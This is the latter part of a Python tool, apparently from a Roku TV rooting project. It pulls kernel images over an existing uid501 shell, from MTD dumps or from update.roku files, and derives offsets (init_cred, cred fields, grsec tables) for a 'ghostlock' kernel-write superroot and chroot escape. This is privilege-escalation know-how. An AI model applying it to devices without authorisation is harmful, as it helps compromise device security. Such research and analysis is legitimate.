    # dedupe candidatos por raw_kernel_sha256 (mantendo origens)
    uniq = []
    by_sha = {}
    for c in candidates:
        sha = c.get("raw_kernel_sha256")
        if sha and sha in by_sha:
            by_sha[sha].setdefault("also_origins", []).append(c.get("origin"))
            continue
        if sha:
            by_sha[sha] = c
        uniq.append(c)
    known, known_path = load_known_kernels()
    # escolher principal: role=main, senao primeiro kernel com offsets uteis
    main = next((c for c in uniq if c.get("role") == "main"), None)
    if main is None:
        main = next((c for c in uniq if c.get("analysis", {}).get("offsets", {}).get("init_cred", "TODO") != "TODO"), None)
    if main is None and uniq:
        main = uniq[0]
    targets = []
    if main:
        targets.append(make_target_entry(main, opts, 0))
    generated = {"schema": 1, "updated": time.strftime("%Y-%m-%d"), "targets": targets}
    # port report
    report = {
        "tool": "tools/fallback_kernel.py",
        "generated_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "host_collection": None,
        "inputs": inputs_report,
        "candidates": [],
        "generated_targets": [t["id"] for t in targets],
        "known_kernels_compare": {},
        "notes": [
            "Derivacao estaticamente por kallsyms embutido + disassembly Thumb-2 + ctl_table.",
            "Um alvo gerado NUNCA e verificado na TV por este script; _draft/_unverified=true.",
        ],
    }
    if summary:
        report["host_collection"] = {
            "host": summary.get("host"), "port": summary.get("port"),
            "banner": summary.get("banner"), "time": summary.get("time"),
            "files": summary.get("files", {}),
            "exec_summary": {k: {"rc": v.get("rc"), "error": v.get("error")}
                             for k, v in summary.get("exec", {}).items()},
            "kallsyms_symbols": summary.get("kallsyms_symbols", {}),
            "mtd_dumps": summary.get("mtd_dumps", []),
            "mtd_scans": summary.get("mtd_scans", []),
        }
    for c in uniq:
        cr = {k: v for k, v in c.items() if k not in ("analysis", "kallsyms")}
        cr["kallsyms"] = c.get("kallsyms")
        cr["analysis"] = c.get("analysis")
        cr["known_compare"] = compare_with_known(c, known)
        report["candidates"].append(cr)
    if main:
        report["known_kernels_compare"] = compare_with_known(main, known) or []
    if known:
        report["known_kernels_file"] = known_path
    report["warnings"] = []
    if not main:
        report["warnings"].append("nenhum candidato de kernel encontrado/analisado")
    elif opts.get("target_id") and any(c.get("role") == "rescue" for c in uniq):
        report["warnings"].append("alvo principal gerado so para o kernel main; rescue fica no relatorio")
    open(os.path.join(outdir, "kernels.generated.json"), "w").write(json.dumps(generated, indent=2) + "\n")
    open(os.path.join(outdir, "port-report.json"), "w").write(json.dumps(report, indent=2) + "\n")
    if emit_json:
        dest = emit_json if emit_json != "" else os.path.join(outdir, "kernels.generated.json")
        if os.path.abspath(dest) != os.path.abspath(os.path.join(outdir, "kernels.generated.json")):
            open(dest, "w").write(json.dumps(generated, indent=2) + "\n")
    # tambem um patch simples sugerindo entrada em kernels.json
    if targets:
        try:
            patch = ["--- a/kernels.json", "+++ b/kernels.json",
                     "@@ adicionar entrada gerada por tools/fallback_kernel.py @@"]
            patch.append("+  substitua o bloco targets em kernels.json pela entrada em kernels.generated.json")
            open(os.path.join(outdir, "kernels.json.patch"), "w").write("\n".join(patch) + "\n")
        except Exception:
            pass
    log("[out ] kernels.generated.json / port-report.json em %s" % outdir)
    if main:
        log("[out ] alvo gerado: %s (%s)" % (targets[0]["id"], targets[0]["kernel"]))
        if report["known_kernels_compare"]:
            for cmp_ in report["known_kernels_compare"]:
                log("[cmp ] vs %s: exact=%s mismatches=%d missing=%d" % (
                    cmp_["known_target"], cmp_["exact_match"],
                    len(cmp_["offsets_mismatches"]) + len(cmp_["superroot_mismatches"]),
                    len(cmp_["offsets_missing"])))
    return generated, report


# compatibilidade: rascunho antigo a partir da coleta uid501
def build_draft(summary, extra_symbols=None):
    ex = summary.get("exec", {})
    build_raw = ex.get("build_info", {}).get("out", "").strip()
    plid = ex.get("build_plid", {}).get("out", "").strip()
    ver = ex.get("proc_version", {}).get("out", "").strip()
    uname = ex.get("uname", {}).get("out", "").strip()
    m = re.search(r"Linux version ([0-9][0-9A-Za-z.\-+]*)", ver)
    kernel = m.group(1) if m else ""
    m2 = re.search(r"([0-9a-fA-F]{2,})\.[0-9A-Fa-f]+_", build_raw)
    build_suffix = m2.group(1) if m2 else ""
    model = "unknown"
    syms = {}
    kt = summary.get("kallsyms_symbols", {}).get("targets", {})
    for k, v in kt.items():
        syms[k] = v
    if extra_symbols:
        for k, names in SYMBOL_MAP.items():
            for n in names:
                if n in extra_symbols:
                    syms[k] = "0x%08x" % extra_symbols[n]
    offsets = {
        "_stext": syms.get("_stext", "TODO"),
        "init_cred": syms.get("init_cred", "TODO"),
        "tcp_wmem_data": syms.get("tcp_wmem_data", "TODO"),
        "__per_cpu_offset": syms.get("__per_cpu_offset", "TODO"),
        "runqueues": syms.get("runqueues", "TODO"),
        "rb_erase": syms.get("rb_erase", "TODO"),
        "current_chrooted": syms.get("current_chrooted", "TODO"),
        "rq_curr": "TODO", "rq_idle": "TODO", "task_fs": "TODO",
        "task_nsproxy": "TODO", "task_real_cred": "TODO", "task_cred": "TODO",
        "fs_root": "TODO", "mnt_namespace_root": "TODO", "page_offset": "TODO",
        "task_size": "TODO", "thread_size": "TODO",
        "ghost_buf": "TODO", "init_task": "TODO", "init_fs": "TODO",
        "init_nsproxy": "TODO", "panic_on_oops": "TODO",
    }
    return {
        "schema": 1, "updated": time.strftime("%Y-%m-%d"), "_draft": True,
        "_note": ("RASCUNHO gerado por tools/fallback_kernel.py a partir do shell uid501. "
                  "Use --scan-mtd/--dump-mtd ... --analyze-dump/--update-roku/--kernel para "
                  "derivar os offsets; NAO use sem validar na TV (docs/PORTING.md/KERNELS.md)."),
        "targets": [{
            "id": "TODO-<modelo>-%s" % (kernel or "kernel"), "ghostlock_version": 2, "model": model,
            "model_ids": [], "model_numbers": [], "model_names": [], "hw_models": [],
            "os": plid or "TODO", "build": build_raw or "TODO",
            "build_suffix": build_suffix, "kernel": kernel, "uname": uname,
            "arch": "armv7" if "armv7" in uname else "TODO",
            "kimage": "TODO/verificar KASLR", "verified": [],
            "offsets": offsets,
            "superroot": {
                "method": "ghostlock-u32-write", "grsec_block": "TODO",
                "grsec_lock": "TODO", "apply": list(APPLY_FLAGS), "flags": {},
                "left_enabled": list(LEFT_ENABLED), "verified": [],
                "lock_optional": False,
                "note": "TODO: derivar ctl_table grsec com --kernel/--update-roku/--scan-mtd",
            },
        }],
    }


def main():
    ap = argparse.ArgumentParser(
        description="Coleta/analise de kernel Roku via uid501 e update.roku/dumps (somente leitura)")
    ap.add_argument("--host", required=False, help="IP da TV (u501sh ativo na porta 2223)")
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--out", default=None)
    ap.add_argument("--no-libs", action="store_true")
    ap.add_argument("--kernel", action="append", default=[], metavar="FILE",
                    help="analisa kernel/uImage/ELF/AImage/dump/update local (pode repetir)")
    ap.add_argument("--system-map", default=None, help="System.map local (compatibilidade)")
    ap.add_argument("--update-roku", action="append", default=[], metavar="FILE",
                    help="analisa update.roku local (decripta AES/TAR/AImage se necessario)")
    ap.add_argument("--dump-mtd", action="append", default=[], metavar="NOME_OU_MTDN",
                    help="dump COMPLETO read-only da particao MTD via uid501 (READCHUNK)")
    ap.add_argument("--scan-mtd", action="append", default=[], metavar="NOME_OU_MTDN",
                    help="extrai kernel da particao MTD via uid501 READCHUNK (le so cabecalhos/secao)")
    ap.add_argument("--analyze-dump", action="store_true",
                    help="analisa os arquivos gerados por --dump-mtd")
    ap.add_argument("--chunk-size", type=int, default=4, metavar="MB",
                    help="tamanho do chunk READCHUNK/dump em MiB (1..8, default 4)")
    ap.add_argument("--max-bytes", type=int, default=0,
                    help="limite de bytes para --dump-mtd/--scan-mtd (0=particao inteira)")
    ap.add_argument("--no-progress", action="store_true")
    ap.add_argument("--emit-json", nargs="?", const="", default=None, metavar="FILE",
                    help="grava kernels.generated.json no OUT (sem valor) ou no FILE")
    ap.add_argument("--report", default=None, help="caminho do port-report.json (default OUT/port-report.json)")
    ap.add_argument("--target-id", default=None)
    ap.add_argument("--model", default=None)
    ap.add_argument("--model-ids", default=None,
                    help="lista CSV de model_ids compativeis (H536X usa H536X,PTV24G5YR2CP); obrigatoria para match seguro")
    ap.add_argument("--model-numbers", default=None,
                    help="lista CSV de model-number especificos (ex.: H536X; OBRIGATORIO para alvo H536X)")
    ap.add_argument("--model-names", default=None,
                    help="lista CSV de model-name especificos (ex.: PTV24G5YR2CP; OBRIGATORIO para alvo H536X)")
    ap.add_argument("--hw-models", default=None,
                    help="lista CSV de HW/models informativos (ex.: H000X; sozinho NUNCA aprova H536X)")
    ap.add_argument("--os-version", default=None)
    ap.add_argument("--build", default=None)
    ap.add_argument("--build-suffix", default=None)
    ap.add_argument("--arch", default="armv7")
    ap.add_argument("--kimage", default=None)
    ap.add_argument("--verified", default=None,
                    help="lista separada por virgula de verificacoes de hardware ja feitas (ex.: read,root,chroot-escape)")
    ap.add_argument("--superroot-verified", default=None,
                    help="lista separada por virgula de verificacoes do superroot (ex.: mount,proc,dmesg,...)")
    ap.add_argument("--lock-optional", action="store_true",
                    help="marca superroot.lock_optional=true (so se o modo lock foi validado)")
    ap.add_argument("--keep-temp", action="store_true")
    args = ap.parse_args()

    local_inputs = bool(args.kernel or args.update_roku or args.analyze_dump)
    if not args.host and not local_inputs:
        ap.error("informe --host (u501sh) e/ou --kernel/--update-roku/--analyze-dump")
    if (args.dump_mtd or args.scan_mtd) and not args.host:
        ap.error("--dump-mtd/--scan-mtd exigem --host (u501sh na porta --port)")
    base = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "..",
                        "brightscript-re", "fallback")
    outdir = args.out or os.path.join(os.path.abspath(base), "%s-%s" % (
        args.host or "offline", time.strftime("%Y%m%d-%H%M%S")))
    os.makedirs(outdir, exist_ok=True)
    chunk_bytes = max(1, min(8, args.chunk_size)) * 1024 * 1024

    summary = None
    artifacts = []
    if args.host:
        summary = collect(args.host, args.port, outdir, get_libs=not args.no_libs,
                          dump_mtd_names=args.dump_mtd, scan_mtd_names=args.scan_mtd,
                          chunk_bytes=chunk_bytes, max_bytes=args.max_bytes,
                          progress=not args.no_progress, artifacts=artifacts)

    candidates = []
    inputs_report = []
    # candidatos diretos de --scan-mtd
    for scan in artifacts:
        inputs_report.append({k: v for k, v in scan.items() if k != "kernels"})
        candidates.extend(scan.get("kernels", []))
    # analyzes de --dump-mtd
    if args.analyze_dump and summary:
        for d in summary.get("mtd_dumps", []):
            if d.get("error") or not d.get("file"):
                continue
            print("[analyze] dump MTD %s -> %s" % (d.get("name"), d.get("file")))
            r = inspect_local_file(d["file"], outdir)
            inputs_report.append({"kind": "mtd_dump", "dump": d, "format": r.get("format"),
                                  "sha256": r.get("sha256")})
            for k in r.get("kernels", []):
                k["role"] = k.get("role") or ("main" if d.get("name", "").lower() == "firmware" else None)
                candidates.append(k)
    # system map (compat)
    extra_syms = {}
    if args.system_map:
        for line in open(args.system_map, errors="replace"):
            parts = line.split()
            if len(parts) >= 3:
                try:
                    extra_syms[parts[2]] = int(parts[0], 16)
                except ValueError:
                    pass
        print("[sysmap]", len(extra_syms), "simbolos")
    # arquivos locais --kernel
    for kp in args.kernel:
        print("[kernel]", kp)
        r = inspect_local_file(kp, outdir)
        inputs_report.append({"kind": "kernel_file", "path": kp, "size": r.get("size"),
                              "sha256": r.get("sha256"), "format": r.get("format"),
                              "warnings": r.get("warnings", [])})
        candidates.extend(r.get("kernels", []))
        open(os.path.join(outdir, "kernel_analysis.json"), "w").write(json.dumps(r, indent=2) + "\n")
    # update.roku
    for up in args.update_roku:
        print("[update.roku]", up)
        r = inspect_update_roku(up, outdir, log=print, keep_temp=args.keep_temp)
        inputs_report.append({"kind": "update_roku", "path": up, "size": r.get("size"),
                              "sha256": r.get("sha256"), "md5": r.get("md5"),
                              "format": r.get("format"), "steps": r.get("steps"),
                              "warnings": r.get("warnings")})
        rep = r.get("report") or {}
        if rep.get("manifest"):
            print("[manifest]", {k: rep["manifest"].get(k) for k in
                                 ("update_name", "mfr", "date", "manifest_id", "slot")
                                 if k in rep["manifest"]})
        for k in r.get("kernels", []):
            candidates.append(k)
        open(os.path.join(outdir, "update_roku_analysis.json"), "w").write(json.dumps(r, indent=2) + "\n")
    # metadados do alvo: deduzir build do update/main se nao passado
    opts = {"target_id": args.target_id, "model": args.model, "model_ids": args.model_ids,
            "model_numbers": args.model_numbers, "model_names": args.model_names,
            "hw_models": args.hw_models, "os_version": args.os_version,
            "build": args.build, "build_suffix": args.build_suffix, "arch": args.arch,
            "kimage": args.kimage,
            "verified": [x.strip() for x in (args.verified or "").split(",") if x.strip()],
            "superroot_verified": [x.strip() for x in (args.superroot_verified or "").split(",") if x.strip()],
            "lock_optional": bool(args.lock_optional)}
    # deduzir build/model de update report se nao fornecidos
    if not opts["build"]:
        for c in candidates:
            if c.get("member"):
                opts["build"] = c["member"]
                break
    if not opts["model"]:
        for inp in inputs_report:
            pass
    generated, report = write_outputs(outdir, summary, candidates, inputs_report, opts, emit_json=args.emit_json)
    if args.report:
        open(args.report, "w").write(json.dumps(report, indent=2) + "\n")
    print("Feito. Revise port-report.json, kernels.generated.json e docs/PORTING.md antes de usar qualquer offset.")


if __name__ == "__main__":
    main()
